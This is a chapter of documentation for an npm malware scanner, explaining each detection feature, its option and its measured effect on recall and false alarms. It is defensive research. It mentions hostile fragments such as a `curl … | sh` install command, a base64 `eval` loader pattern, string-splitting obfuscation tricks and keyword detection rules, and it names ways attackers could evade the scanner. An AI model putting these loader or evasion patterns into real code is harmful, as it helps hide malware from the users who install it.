# 5. Features: what each option does and why it exists

Chapter 2 gave the core: NCD of chunks against references, nearest neighbour, LZJD to pick
candidates. Every feature in this chapter was added because an experiment showed a specific
weakness of that core. For each one: the problem, the idea (with one picture), what the code
does, which option controls it, and what it changed in the measurements. Chapter 8 tells the
same story in time order.

| Feature | Option | Default | In `--mode known` | Added in |
|---|---|---|---|---|
| Normalised view | `-n` | 0 | 1 | v4 |
| Content-defined chunking | `-c` | 0 | 2 (normalised view only) | v4 |
| Payload decoding | `-e` | 1 | 2 (payload files) | v4, files in v6 |
| Repeat collapsing | `-x` | 0 | 1 | v6 |
| Tiny raw chunks left out | `-m` | 256 | 256 | v3 |
| Install scripts | always | | | v2, own threshold in v3 |
| Boilerplate references dropped | `-b` | 1 | 1 | v3 |
| Benign check | `-B`, `-g`, `-G`, `-q` | off | margins 0.10 / 0.07, `-q 64` | v6 |
| Behavioural primitives | `--mode new` | off | off | v5 |
| Tiny normalised chunks left out | `-M` | 0 | 256 | v11 |
| Closest groups | `-k` | 0 | 0 | v1 |
| k nearest, chosen by calibrate | `-C` | R1, the closest alone | R1 | v12 |
| AST view | `-a`, or `-C` | off | off | v13 |
| De-obfuscation | `--clean` | off | off | v14 |
| Install-script rule | `--script-rule` | 0 | 1 | v16 |
| JavaScript count model | `--count-model` | 0 | 1 | v17 |
| Code shapes for the count model | `--grammar` | 0 | 0 | v18 |
| Install tracing | `--trace` | 0 | 1 | v19 |
| Count model of install commands | `--script-model` | 0 | 1 | v19 |
| Names that stay visible | `--fixed-names` | 0 | 1 | v20 |
| Points for telling words | `--word-points` | 0 | 0 | v20 |

**Five of these are built, tested and off:** the k-nearest rules, the AST view, de-obfuscation, code shapes and the points for telling words. (One more idea, the
keyword rule on files that an install script starts, is built and reported but has no vote, section 5.20.) None of
the first four brought a gain on the six test sets, and the points missed their limit. (De-obfuscation does help clearly on obfuscated code, section 5.14, which those sets
do not measure.) They stay in the program because Stage 1 is not being optimised for one dataset: a general feature may pay off on
other references. Be ready to say that at the fair, because "why did you build it and leave it off?" is a
good question with a good answer.

## 5.1 Two views: raw and normalised

### Problem

Renaming identifiers, changing strings and numbers, and reformatting change most bytes of a
file without changing what it does. On raw bytes a renamed copy looks almost foreign: in the
lab, the renamed invoice scores 0.77 against the original, close to the 0.86 of unrelated code
(exercise 2.1). In v4's benchmark, the rename transform T2 cut raw-view recall at 0.19 to 0.8%
(`experiments/v4/README.md`).

### Idea

Compare a second, simplified copy of the code in which everything an attacker can change for
free is replaced by a placeholder.

**Hardware picture: comparing netlists, not layouts.** Two chips can have the same netlist
(the same gates wired the same way) with different placement, different wire names and
different routing. Comparing layouts says they differ; comparing netlists says they are the
same design.

**Software reality.** The normalised view (`normalise_js()`, chapter 4, section 4.4) drops
comments, whitespace and `;`, turns strings into `S`, numbers into `N`, ordinary identifiers into
`I`, and regular expressions into `R`, and keeps keywords and a few behaviour-revealing names
(`require`, `process`, `Buffer`, `module`, `exports`, …). The renamed invoice and the original
produce the **same** token stream, so the exact hash gives a distance of 0.0000 without running
the compressor (exercise 5.1).

### What the code does

With `-n 1` the scanner loads a second malware reference set from the normalised streams of the
same files (`load_references_from()` with `norm_view_options()`), with an exact hash table, and
scores each JavaScript file's normalised chunks against it. The package score is the lower of
the two views. Install scripts are not normalised: the normalised view collects JavaScript only.

The report adds `score_raw`, `score_normalized`, `score_view` (`raw` or `normalized`),
`normalized_match`, and a `normalized_chunks` array with each normalised chunk's length,
distances and verdict.

### The cost of the idea

A normalised stream is much less specific. Small generic shapes such as `module .exports ={I :S }`
(24 bytes) are shared by thousands of files, benign ones included. That cost showed up later as
false alarms (section 5.11). The improvement plan states the general trade-off: deeper
normalisation is harder to fool but "make[s] more programs look alike, benign ones included"
(`docs/stage1-improvement-plan.md`, section 4). That is why the raw view stays: the normalised
view is added next to it, not in its place.

### What it changed

v4, on 480 transformed malware variants and 232 benign controls, threshold 0.19: overall recall
from 9.8% to 64.8%; T1 (reformatting) from 15.8% to 90.8%; T2 (renaming) from 0.8% to 90.0%.
Benign false alarms rose from 0% to 2.6%. The normalised view set the package score for 405 of
the 480 malware variants (`experiments/v4/README.md`).

## 5.2 Content-defined chunking

### Problem

Fixed windows start every 4 KiB. Insert junk at the top of a file and every later window
starts at a different place in the code, so no target window lines up with a reference window.

### Idea

Choose cut points by content, so that a cut stays attached to the code around it when bytes are
inserted or deleted elsewhere.

**Hardware picture: frame sync on a serial line.** A receiver does not count bits from power-up
to find frame boundaries; it looks for a sync pattern in the data. If bits are inserted
upstream, it still re-locks on the next sync pattern.

**Software reality.** `split_buffer_cdc()` cuts where the low 13 bits of a gear rolling hash
are zero, with chunks between 2 and 16 KiB (chapter 4, section 4.2). The "sync pattern" is any
13-byte window whose hash has those bits clear.

### Options

- `-c 0`: fixed windows in both views (default).
- `-c 1`: CDC in both views.
- `-c 2`: CDC in the normalised view only; known mode uses this.

### Why only the normalised view

v4 tried both. CDC on the raw view made the run faster (reference chunks fell from 190,939 to
97,927) but **lost** recall on padded files: T3 at 0.19 fell from 22.5% to 16.7%. The reason
was that fixed overlapping windows had kept "a mostly-original chunk after the 18 KiB insertion"
(`experiments/v4/README.md`), and CDC's larger, non-overlapping chunks did not. With CDC only on
the normalised view (`-c 2`), T3 became a small gain instead (30.0%). The lesson: a technique
that is right in theory can lose to the overlap of the simple version. It is measured, not
assumed.

## 5.3 Payload decoding

### Problem

Attackers hide code in base64 or hex strings and decode it at run time, for example
`eval(Buffer.from("…", "base64").toString())`. The bytes of the encoded string look like nothing
in the references. v4's T4 transform does exactly this to a whole file, and the raw view caught
0% of T4 variants at any threshold (`experiments/v4/README.md`).

### Idea

Decode what looks encoded, and compare the decoded text.

**Hardware picture: decompress the firmware image before diffing.** Two firmware files that
differ only in their compression look completely different as bytes. You unpack both, then
compare.

**Software reality.** Chapter 4, section 4.4 shows the decoders. A candidate is a whole file
or a string literal of at least 16 characters that is pure base64 (with at most two `=`) or
pure even-length hex, and whose decoded bytes are at least 85% printable text (UTF-8 allowed).
Decoded payloads are searched again for nested payloads, up to two levels.

### Options

- `-e 0`: no decoding.
- `-e 1` (default): decoded text is normalised and **inserted** into the normalised stream,
  just before the string's `S`; a file that is one payload is replaced by its decoded text. The
  raw view is unchanged.
- `-e 2` (known mode): as `-e 1`, and every payload also becomes a **file of its own**,
  `<file>#payload<n>`, in both views: the decoded bytes in the raw view, their normalised copy in
  the normalised view.

Note: `-e` matters only where something decodes. With `-n 0` and `-e 1`, nothing is decoded,
because inline decoding lives in the normalised view. `--mode new` sets `-e 0`.

### Why payload files

With inline decoding only, the wrapper stays in the same stream as the decoded code. For a
small file, the wrapper (`eval`, `Buffer.from`, the `S` marker) is a large share of the bytes and
dilutes the match. As a file of its own, the decoded code is compared on its own. v6 credits
payload files with lifting T4 from 93.3% to 96.7% in known mode (`experiments/v6/README.md`,
"Ablation"). In the lab, the inline view of `encoded@1.0.0` scores 0.158 and the payload file
0.0000 (exercise 5.3).

## 5.4 Repeat collapsing

### Problem

v4's T3 transform pads a file with 18 KiB of generated dead code. Even with the normalised view,
the padding dilutes the real code. In v5's known mode, T3 was the weakest tier at 79.2%
(`experiments/v6/README.md`, table "Result").

### Idea

Generated padding repeats. After normalisation, dead functions with different names become the
same token block many times over. Remove blocks that repeat.

**Hardware picture: removing NOP padding before comparing two binaries.** Two builds of the same
program may differ by alignment padding, runs of NOPs between functions. Strip the runs and the
code lines up.

**Software reality.** `collapse_repeats()` cuts the normalised stream after every `}` and
before every `function` token, and drops every block of 16 bytes or more that occurs 3 or more
times in the file, in references and targets alike (chapter 4, section 4.4). With `-x 1`, a
padded file "normalises to almost exactly its original code" (`experiments/v6/README.md`).

### What it changed

T3 rose from 79.2% to 94.2% in v6, attributed to repeat collapsing (`experiments/v6/README.md`,
"Ablation"). In the lab, the padded invoice (40 inserted dead functions) scores 0.218 in the
normalised view without collapsing and 0.0000 with it (exercise 5.2).

### Its limit

It removes **repeated** filler. v6 says it plainly: "varied, unique dead code would not be
removed". An attacker who generates distinct dead code defeats it. This is one of the
robustness questions in chapter 10.

## 5.5 Tiny raw chunks: `-m 256`

### Problem

NCD is unreliable on small inputs (chapter 2, section 2.5). In v2, the 10 benign false alarms
at 0.19 came from two sources: compiled-TypeScript stubs of 44 to 200 bytes that matched equally
generic stubs in malware, and libraries copied by typosquats (`experiments/v2/README.md`).

### Idea

Do not let a chunk too short to measure decide a package.

**Hardware picture: a signal shorter than the noise.** A pulse a few samples long cannot be told
from noise, however good the receiver. You need a minimum integration window before you trust a
detection.

**Software reality.** In `write_package()`, a JavaScript chunk shorter than `-m` bytes (default
256) is marked `"ignored": true`. It is still scored and still in the report, with its text and
match, but it does not set the package score, does not appear in `matched_packages` and cannot
flag the package. Install-script chunks are never ignored, whatever their size: a one-line
`curl … | sh` is short by nature.

If every chunk of a package is an ignored JavaScript chunk, the largest one is un-ignored, sets
the score, and the report adds `"low_confidence": true`. Every package with JavaScript still
gets a score for Stage 2. Exercise 5.4 shows it with the one-line `tiny` target.

### What it changed

In v3: benign false alarms at 0.19 from 10 to 5 of 400, at a cost of recall on the new-campaign
sets from 10.3% to 9.0% (`mal_shape`) and 12.0% to 11.5% (`mal_stream`) (`experiments/v3/README.md`).

## 5.6 Install scripts

### Problem

Many attacks live only in `package.json` (chapter 1, section 1.4). v1 kept only JavaScript and
had to drop 2,970 such packages (`dataset_index.md`).

### Idea

Treat the install-script commands as one more small "file" to compare.

**Hardware picture: the reset vector.** The code at the reset vector runs at power-up, before
anything else, whether or not anyone calls it. Install scripts are npm's reset vector: they run
on install, before the developer imports anything.

**Software reality.**

- In a target package, `collect()` reads only the root `package.json` and passes it to
  `install_scripts()` (chapter 4, section 4.6), which returns the `preinstall`, `install` and
  `postinstall` commands, one per line. That text is scored like a file and reported as
  `package.json` with `kind` `install_script`.
- Reference sets never contain `package.json` (that would be dangerous to store and could run if
  someone ran npm in the folder). They store the same text as `install_scripts.txt`, which the
  scanner reads whole and also tags as an install script.
- The v2 dataset left out commands that only launch a local `.js` file (`node index.js`), since
  the file itself is kept and the command alone matches benign packages (`dataset_index.md`).

### A separate threshold

Script texts are short (28 to 450 bytes in v2, `experiments/v2/README.md`), so their NCDs run
higher than JavaScript's, and a single threshold either misses scripts or flags too much
JavaScript. `-s` sets the install-script threshold (default 0.45; 0.50 in both modes). In v3, at
`-t 0.19 -s 0.45`, script-only malicious packages recalled rose from 2 of 36 to 7 of 36, with 0
of 64 popular benign packages with install scripts flagged (`experiments/v3/README.md`). The 0.45
came from the v2 measurement, where the lowest benign script scored 0.462, not from the test set.

Install-script chunks skip the benign check (section 5.8): they are judged on their malware
distance alone.

## 5.7 Boilerplate references: `-b`

### Problem

Malware packages carry the same compiled stubs as benign packages: `"use strict"`, an
`__esModule` marker, `__exportStar(require(…), exports)`. A benign package that re-exports a
library then looks close to malware for no reason.

### Idea

Remove reference chunks that contain nothing but a stub.

**Hardware picture: ignore the pad ring.** Every chip has a pad ring and a power grid built from
the same standard cells. Two chips that share only those are not related designs; you compare
the cores.

**Software reality.** With `-b 1` (default), `load_references_from()` drops raw malware reference
chunks for which `is_boilerplate()` returns 1 (chapter 4, section 4.5). It applies only to the
raw malware set: the normalised and benign sets keep every chunk. The load line reports the count,
`(1 boilerplate dropped)` in the lab.

### What it changed

v3: 322 of 51,351 distinct reference chunks dropped; benign false alarms at 0.19 fell from 5 to 1
of 400, for 0.3 points of recall on `mal_shape` (`experiments/v3/README.md`).

## 5.8 The benign check: `-B`

### Problem

Even after the fixes above, a nearest-neighbour search against malware alone flags benign code
whenever malware contains similar code. And malware often does: many malicious packages ship a
full copy of a real library, templates, configs or bundler output. In v5's known mode at 0.62,
82 of 232 benign controls (35.3%) were flagged (`experiments/v6/README.md`).

### Idea

Also measure how close each chunk is to known **benign** code, and only count it when it is
clearly closer to malware.

**Hardware picture: common-mode rejection.** A differential amplifier does not look at one wire;
it looks at the difference between two. Noise that appears on both wires (common mode) cancels,
and only the signal that differs between them is amplified.

**Software reality.** Code that is equally close to malware and to benign code (a copied library,
a template, a stub) is "common mode": it says nothing about malice. The rule only lets a chunk
count when the malware side wins by a margin:

```
flagged  ⇔  ncd_malware ≤ threshold  and  ncd_malware + margin < ncd_benign
```

In code, `chunk_flagged()` in `src/main.c` (chapter 4, section 4.11).

### Options

- `-B <dir>`: the benign reference directory. Flat layout: `<package>@<version>/<file>`.
- `-g`: the raw margin (default 0; 0.10 in known mode).
- `-G`: the normalised margin (default 0; 0.07 in known mode).
- `-q`: LZJD candidates for the benign sets (default: the `-p` value; 64 in known mode).

With `-B`, the scanner loads a benign raw set and, with `-n 1`, a benign normalised set, both with
exact hashing. Every raw and normalised chunk is scored against them. Install scripts are not
vetoed.

The report adds, per chunk, `benign_ncd` and `benign_match` (the closest benign file), and per
package `benign_vetoed`: how many chunks were within their threshold but lost to the benign side.

### What it changed

The v6 ablation on the test benchmark at thresholds 0.70 / 0.65 (`experiments/v6/README.md`):

| Benign veto | T1 | T2 | T3 | T4 | Benign flagged |
|---|---|---|---|---|---|
| Off | 97.5 | 95.0 | 94.2 | 97.5 | 59.1% |
| Margin 0 | 97.5 | 94.2 | 94.2 | 96.7 | 8.6% |
| Margins 0.10 / 0.07 | 97.5 | 94.2 | 94.2 | 96.7 | 1.3% |

The veto is what made high thresholds (0.70) usable: they catch disguised malware, and the veto
removes the benign code they would otherwise catch. It cost one T2 and one T4 package.

### `-q 64` versus `-q 256`

The benign sets are large, so their prefilter dominates the extra cost. With `-q 64` the v6 run
took 469 s instead of 700 s, with the same recall and 5 instead of 3 of 232 benign controls
flagged: two packages lost their veto because their closest benign chunk was not among the 64
candidates (`experiments/v6/README.md`). 64 is the known-mode default.

### Its limits

- The false-alarm rate depends on the benign set. A real library that malware copies and that is
  missing from the benign references still raises an alarm (`mime-db` in v6).
- An attacker who knows the rule could hide malicious lines inside a copy of a popular library to
  make the chunk closer to benign code. The improvement plan lists this as an open robustness
  test (`docs/stage1-improvement-plan.md`, section 7).

## 5.9 Behavioural primitives: `--mode new`

### Problem

Known mode cannot see a family that has no reference. On the v2 time split, where most test
packages share no code shape with older malware, the v4-style settings recalled 33.2% at 0.19
(`experiments/v5/README.md`, "New-campaign mode").

### Idea

Add a second, independent signal that does not depend on references: look for the combinations
of behaviours that stealers and droppers need (chapter 1, section 1.5: collect, encode, send).

**Hardware picture: a watchdog with a combinational trip condition.** A watchdog does not
understand the program; it trips when certain signals are asserted together (for example
"writing to flash" while "not in update mode").

**Software reality.** `primitives_scan()` looks for 68 case-insensitive needles in 10 categories,
and `primitives_flagged()` applies combinations such as "network and host name" or "evaluation
and decoding" (chapter 4, section 4.9). The package is flagged if the NCD rule **or** the
primitive rule fires. The report adds `primitive_score` (how many categories are present),
`primitive_flagged` and `primitive_hits` (their names).

### What it changed and what it costs

v5, new-campaign set (500 malware, 464 benign), at the deployed 0.50 threshold: 375/500 (75.0%)
recall with 77/464 (16.6%) benign flagged. The primitive channel alone flagged 353 of 500 malware
packages (`experiments/v5/README.md`). The rules were selected from this same v2 data, so the 75.0% may be optimistic.

The cost is false alarms: it is keyword matching. v5 found that the `eval` plus `decode` rule
fired on every one of the 58 base64-wrapped benign controls in T4, and ordinary code that uses
`child_process` plus network can trigger it (`docs/stage1-improvement-plan.md`). Exercise 1.2 shows
a harmless status checker flagged by "network plus host name". New mode also has no benign veto.

Known mode used the install-script half of this rule from v16 (section 5.15) until v19, when a count model took over its
vote (section 5.21).

## 5.10 The two modes

```
--mode known  =  -c 2 -n 1 -e 2 -x 1 -b 1 -t 0.70 -u 0.65 -s 0.50 -g 0.10 -G 0.07 -q 64 -M 256
                 --script-rule 1 --count-model 1 --trace 1 --script-model 1 --fixed-names 1
--mode new    =  -c 0 -n 0 -e 0 -b 1 -t 0.50 -s 0.50, primitives on
```

| | `--mode known` | `--mode new` |
|---|---|---|
| For | renamed and mangled relatives of known malware | campaigns with no reference |
| Views | raw and normalised | raw only |
| References | malware and benign (`-B`; warns without it) | malware only |
| Thresholds | 0.70 raw, 0.65 normalised, 0.50 scripts | 0.50 raw and scripts |
| Extra signals | benign veto, install tracing, two count models (JavaScript and install commands) | behavioural primitives in scripts and JavaScript |
| Last measured | v20 (chapter 9) | v5 |

**What can flag a package in known mode today.** Any one of these is enough:

1. a raw or normalised chunk within its threshold that is clearly closer to malware than to benign code;
2. an install-script chunk within 0.50 of a known malicious one;
3. install commands that the malware counts predict better than the benign ones (section 5.21; with `--script-model 0` the
   keyword rule of section 5.15 decides instead);
4. a window of JavaScript that the malware counts predict clearly better than the benign ones (section 5.16).

Points 1 and 2 need a relative among the references, points 3 and 4 do not. Only point 1 can be cancelled by the
benign references. With tracing (section 5.20) all four also read the files and commands that an install script starts.

Options after `--mode` override it (chapter 3, section 3.2). Known mode prints a warning when
`-B` is missing, because without the veto its high thresholds flag a lot of benign code.

Why two modes instead of one? Because the trade-offs pull in opposite directions: known mode
wants high thresholds plus a veto, new mode wants keyword rules that would add false alarms to
known mode. But the user cannot know in advance which mode a package needs. Merging the two into one pass is therefore
the first of the next steps (chapter 10, section 10.2); it is not built yet.

## 5.11 Tiny normalised chunks: `-M 256`

### Problem

The 256-byte floor of section 5.5 covered raw chunks only. Normalised chunks, including the
normalised copies of decoded payloads, had no floor, and CDC on the normalised view produces many
small chunks. The v10 triage found that 36 of the 69 benign false alarms at 100% references were
caused **only** by normalised chunks of 6 to 236 bytes, 13 of them at NCD 0.00, on shapes such as
`module .exports ={I :S }` (24 B), `S require (S )` (14 B) and `I I I` (6 B). The benign veto did
not catch them, because the benign references rarely held the exact same tiny shape
(`experiments/v10/README.md`).

### Idea

Apply the same floor to the normalised view: the same "signal shorter than the noise" picture as
section 5.5.

**Software reality.** `-M <bytes>` marks normalised chunks shorter than this `"ignored": true`.
They are still scored and reported but do not count towards the verdict, `score_normalized`,
`normalized_match` or `benign_vetoed`; the package gets `ignored_small_norm_chunks`. Unlike the raw
view, there is no fallback: when every normalised chunk is short, the raw view decides alone
(which has its own fallback). Default 0; known mode sets 256.

### How it was chosen and what it changed

v11 fixed the selection rule before looking: 256 bytes if it lost at most 18 malware packages at
p100 (one point of recall), otherwise the largest smaller value within that budget. A sweep from
the stored reports gave (`experiments/v11/README.md`):

| Minimum | p100 recall | p100 benign flagged |
|---:|---|---|
| 0 | 98.0% (1,810/1,846) | 11.50% (69/600) |
| 32 | 98.0% (1,809) | 10.33% (62) |
| 64 | 97.9% (1,807) | 9.00% (54) |
| 128 | 97.6% (1,802) | 7.17% (43) |
| **256** | **97.6% (1,802)** | **5.50% (33)** |

256 bytes lost 8 malware packages, within the budget, and removed exactly the 36 packages the
triage had blamed on short chunks. A re-scan with the new binary matched the sweep with 0
mismatches in 2,446 packages. The 8 lost malware packages were not read, so whether their short
chunks held the malicious code or matched by chance is not known.

## 5.12 Reading tools: `-t`, `-u`, `-k`

- `-t` adds thresholds and verdicts to the report: each chunk's `threshold` and `flagged`, and
  the package's `flagged`. Without `-t` (and without a mode) the report has scores only. `-u` sets
  the normalised threshold (default: the `-t` value).
- `-k <n>` lists, per chunk, the `n` closest reference **groups** with their lowest NCD, in a
  `near` array. A group is the first folder below the reference directory (the code-shape id in
  the shipped sets, or the package name without its version when that folder is
  `<package>@<version>`). It was used in v1 to compute leave-family-out scores, by reading the best
  group that is not the package's own (`experiments/v1/README.md`), and the k-nearest rules of
  section 5.18 are built on it. Groups whose chunks were all dropped or not among the
  candidates do not appear. Since v12 it covers the normalised view as well.

## 5.13 The AST view: `-a`

### Problem

The normalised view hides names, strings and numbers, but it keeps how the code is written. A
minifier changes exactly that. These two lines do the same thing and give different normalised
streams:

```js
if (ready) { send(data); }
ready && send(data);
```

### Idea

Parse the code into its syntax tree, write the tree out in one fixed form, and compare that.

**Hardware picture: logic equivalence after synthesis.** Two engineers write the same function in
different Verilog styles, one with `if`, one with `?:`. The source texts differ, but after synthesis to
one standard cell library the gates are the same. The standard form is that library: many ways of
writing something map to one.

**Software reality.** `ast_js()` (chapter 4, section 4.14) applies 14 rules while it writes the tree.
Some of them:

| Written as | Becomes |
|---|---|
| `a && b();` | `if (a) { b(); }` |
| `return a ? b : c` | `if (a) { return b } else { return c }`, then without the `else` |
| `x["name"]` | `x.name` |
| `a(), b();` | two statements |
| `!0`, `void 0` | `true`, `undefined` |
| `(a) => a.b` | `function (a) { return a.b }` |

Names, strings and numbers become `I`, `S` and `N` as in the normalised view. The full list and the
encoding are in `src/ast_view.h`.

The rules do not undo real obfuscation. A string moved into a lookup table, or a function flattened
into one big `switch`, gives a different tree, and the AST view sees a different program.

### What the code does

The view is built like the normalised one: JavaScript only, content-defined chunks, repeat
collapsing, payload files, exact hash, benign check with the margin of `-G`, minimum length of `-M`. An
AST chunk at or below the threshold given by `-a` flags the package, next to the other two views.
The report adds `score_ast`, `ast_threshold`, `ast_flagged`, `ast_match`, `ignored_small_ast_chunks`
and `ast_chunks`. `score` still comes from the raw and normalised views only, so it stays comparable
with earlier reports.

The view is **off by default**. Its threshold is not picked by hand: `packguard calibrate --ast 1`
measures 12 thresholds on the references and takes the one that catches the most malware without
adding more than one point of false alarms, and `-C calibration.json` applies it.

### What it changed

Calibrate chose 0.45 on the p100 references. With it (`experiments/v13/README.md`):

| | View off | View on |
|---|---|---|
| Six test sets, malware caught | 1,802 of 1,846 | 1,802 of 1,846 |
| Benign test packages flagged | 33 of 600 | 35 of 600 |
| Known malware minified by terser | 195 of 200 | 197 of 200 |
| Known malware minified by esbuild | 197 of 200 | 199 of 200 |
| The same rewritten by javascript-obfuscator | 169 of 200 | 169 of 200 |

On minified code it is the best single view: it alone catches 186 of the 200 terser packages, the
normalised view 174 and the raw view 168. But the raw and normalised views together already catch
195, so little is left to add. The test sets could not show a gain at all: every malware package
missed there has too little JavaScript for the view to judge, and most have only an install script.

**A lesson about reading results.** "169 of 200 obfuscated malware packages caught" sounds good until
you obfuscate **benign** packages the same way: 162 of 200 are flagged too, and 161 of those match
nothing but references that contain the obfuscator's own code. 713 malware reference packages do, and no
benign one, so the benign check cannot cancel it. In hardware terms, the scanner mostly detects the test
fixture, not the device under test. (The raw view is better here: it flags 46 of the malware packages
and 1 benign one.) A detection rate means something only next to the false alarms measured under the
same conditions.

## 5.14 De-obfuscation: `--clean`

### Problem

An obfuscator such as `javascript-obfuscator` moves the strings of a program into one table and reads
them through a function. This line

```js
console.log('Invoice for ' + s.customer);
```

becomes something like this, plus about a kilobyte of table, decoder and rotation loop that is the same in
every file the tool touches:

```js
console[_0x1be196(0x17f)](_0x1be196(0x178) + _0x46f4ef[_0x1be196(0x177)]);
```

No view of this chapter survives that. The words are gone from the raw view, and the normalised and AST views
see calls where there were properties and strings. Worse, the tool's own kilobyte is what stays the same,
so the scanner recognises the tool.

### Idea

Take the tool's work off first, then compare as before.

**Hardware picture: descrambling a link.** A serial link sends its data through a scrambler, a known shift
register with an unknown start value. You do not compare scrambled captures with each other. You find the
start value, using the frame's CRC to know when you have the right one, and compare the frames.

**Software reality.** `clean_js()` (chapter 4, section 4.15) works on the syntax tree and returns new source
text. It never runs the package's code. The rotation of the table is the unknown start value, and the
tool's own `parseInt` checksum is the CRC.

| Step | Example | Where |
|---|---|---|
| String tables, rotated, in base64 or RC4 | `d(0x17f)` → `'log'` | files that show the tool |
| Lookup objects | `o.add(a, o.key)` → `a + 'exec'` | files that show the tool |
| Tidying | `a['b']` → `a.b`, `!![]` → `true`, `'\x20'` → `' '` | files that show the tool |
| Small string tricks | `'chi' + 'ld_process'`, `[…].reverse().join('')`, `String.fromCharCode(…)` → one string | every file |
| Hidden code | a string passed to `eval` or `Function` becomes a payload file | every file, with `-e 2` |

What it does not recognise stays as it was. A file that shows the tool's table but could not be read is
**unsolved**, and the report counts it. The tool's functions are removed only when they hold nothing but the
tool's own code, so that malware cannot hide between them.

### What the code does

`--clean only` cleans every JavaScript file of the references **and** of the scanned packages before any view
reads it. Both sides must be treated the same way: a clean target compared with an obfuscated reference would
match less than before. `--clean both` keeps the original chunks as well and adds the cleaned text as
`<file>#clean`, and either can flag. The report adds one field:

```json
"clean": {"mode": "only", "changed": 1, "solved": 1, "unsolved": 0}
```

`packguard clean <file>` prints the cleaned code, which is the quickest way to see what it does.

### What it changed

Calibrate caught 1,492 of 2,000 malware packages with `only` (1,502 without), so `only` was the mode of the
experiment (`experiments/v14/README.md`):

| | Cleaning off | `only` |
|---|---|---|
| Benign packages flagged after the tool's default | 151 of 200 | 10 of 200 |
| … after its high preset | 49 of 100 | 41 of 100 |
| Known malware that matches its own original after the tool's default | 32 of 200 | 174 of 200 |
| Strings of obfuscated benign code in their place | 22% | 99.5% |
| Malware references with a string table, solved | | 609 of 634 |
| Six test sets, malware caught | 1,802 of 1,846 | 1,799 of 1,846 |
| Benign test packages flagged | 33 of 600 | 33 of 600 |
| Scanning 200 packages, half of them obfuscated | 117 s | 77 s |
| Loading the references | 88 s | 113 s |

**What the high preset shows.** It also adds code against debuggers and console output, which the cleaner does
not know. That code stays, the same parts in every file, and 41 of 100 benign packages match one malware
reference that carries it. It is the old problem again, only smaller: whatever the tool adds and the cleaner
leaves is what the scanner recognises.

**A lesson about cleaning both sides.** The three packages lost on the test sets carry an obfuscated file with
a syntax error. The cleaner cannot read it, so it stays obfuscated, while its near-copies in the references
were cleaned. Its distance to them went from 0.01 to 0.72. In hardware terms: if one end of the link
descrambles and the other does not, the frames no longer match, although the data is the same. `both` keeps
the scrambled captures too, at the price of comparing more.

## 5.15 The install-script rule: `--script-rule`

### Problem

v15 looked at 498 malware packages that known mode missed when their own name was taken out of the references. 175 of
them hold nothing but an install script. Such a script is one short line, and a new campaign writes a new line, so the
distance to known scripts is no help. Yet the scanner already had a rule for this, the primitives of section
5.9, and only `--mode new` used it (`experiments/v15/README.md`).

### Idea

Use the rule in known mode too, but for install scripts only.

**Hardware picture: the watchdog, moved to one bus.** The same trip condition is noisy on a bus where everything talks
to everything, and quiet on a bus where such traffic is rare. Ordinary JavaScript uses the network and reads the host
name all the time. An install script that does both is rare.

**Software reality.** `primitives_flagged()` judges the package's install scripts: network use **together with** reading the
host or environment, running a command, encoding or a sensitive path. Nothing was tuned, the rule is the one of v5. The
report adds `primitive_score`, `primitive_flagged` and `primitive_hits`.

### What it changed

It is the only feature since v11 that raised recall on the six test sets (`experiments/v16/README.md`):

| | Before | With the rule |
|---|---|---|
| Six test sets, malware caught | 1,802 of 1,846 (97.6%) | **1,821 of 1,846 (98.6%)** |
| … the 662 that share nothing with the references | 623 (94.1%) | **642 (97.0%)** |
| Benign packages that have an install script, flagged by the rule | | 18 of 1,922 (0.9%) |

The benign test packages hold no install scripts, so their unchanged 33 of 600 says nothing about this rule. The last row was
measured for that reason. Few packages have an install script at all: 2.8% of the 90,371 npm packages that v15 found by search. From the two numbers
v16 estimates about 3 more false alarms in 10,000 ordinary packages. That is an estimate, not a measurement.

**Its limits.** The rule is a list of words. An attacker who moves the command into a `.js` file or writes it in another
way avoids it. Of the 25 malware packages that v16 to v18 missed on the test sets, 24 do have an install script, one that
shows none of these combinations.

**Since v19 the rule has no vote in known mode.** The count model of section 5.21 judges install commands instead. The rule still runs, and the report
still shows its words and its opinion, because words are easier to read than a score. With `--script-model 0` it votes again.

## 5.16 The count model for JavaScript: `--count-model`

### Problem

Every view so far asks "is this close to a known sample?". Code without a relative among the references gets no
answer, and every reference costs time and memory.

### Idea

Do not keep the samples, keep **statistics** of them. Count once which piece of a syntax tree follows which, in malware and in
harmless code, and ask which of the two tables predicts the scanned code better.

**Hardware picture: two branch predictors.** One was warmed up on malware, the other on harmless
programs. Run the new program through both and compare the mispredictions. The predictor that is wrong less
often was warmed up on the more similar kind of code.

### What the code does

**Step 1: probabilities.** `count_model_score()` reads each file's syntax tree as the AST view writes it (section 5.13), a stream
of tokens from a vocabulary of 141. For every token it asks both tables: how likely was this token after the
three before it? This is **PPM** (prediction by partial matching) with order 3. Three tokens of context may never have been
seen in that order, so the answer blends the long context with shorter ones:

```
p = (count + d · p_shorter) / (total + d)
```

`count` is how often the token followed this context, `total` how often the context occurred, and `d` how many different
tokens followed it (escape method C). `p_shorter` is the same calculation with one token less of context. A made-up example: the
context occurred 10 times, 3 different tokens followed it, ours did 6 times, and the shorter context gives 0.10. Then
p = (6 + 3 · 0.10) / (10 + 3) ≈ 0.48. A context seen often trusts its own counts; a rare one leans on the shorter one.
No token ever gets probability 0.

**Step 2: bits.** A token with probability p costs −log₂ p bits (chapter 2, section 2.12). The token's evidence is the
bits under the benign table minus the bits under the malware table: positive when malware predicts it better.

**Step 3: the best window.** The evidence is summed over windows of 1,024 tokens and divided by 1,024. The package takes its
highest window, as `count_score`. Above **0.1852** bits per token it is flagged. The window is what fights dilution: a small
payload in a large file still fills its own window. A file shorter than a window is still divided by 1,024, so little code
needs strong evidence.

**Since v20 known mode uses a second pair of tables**, counted the same way from text with visible names (section 5.22): 873 tokens in place of 141, windows of
256 and a limit of **0.6866**. The numbers of this section belong to the first pair, which `--fixed-names 0` brings back.

**Is this machine learning?** Expect the question. The two tables hold plain counts of the reference code, 119,149 different runs of
tokens, packed into 408,301 bytes inside the program. There are no weights, nothing is adjusted step by step, and every number can be
checked by counting again. Order, window and limit were picked on calibration data by a rule fixed beforehand. It is
the statistics half of a compressor, without the half that writes the output.

### What it changed and what it costs

On the six test sets nothing is gained: 1,821 of 1,846 malware packages with and without it, and 34 instead of 33 of 600 benign
ones flagged. By itself the model catches 160 of the 1,846. It recognises above all the output of `javascript-obfuscator`
(`experiments/v17/README.md`):

| Rewritten by the tool, default settings | Without the model | With it |
|---|---|---|
| Known malware caught | 169 of 200 | 200 of 200 |
| Harmless packages flagged | 162 of 200 | **200 of 200** |

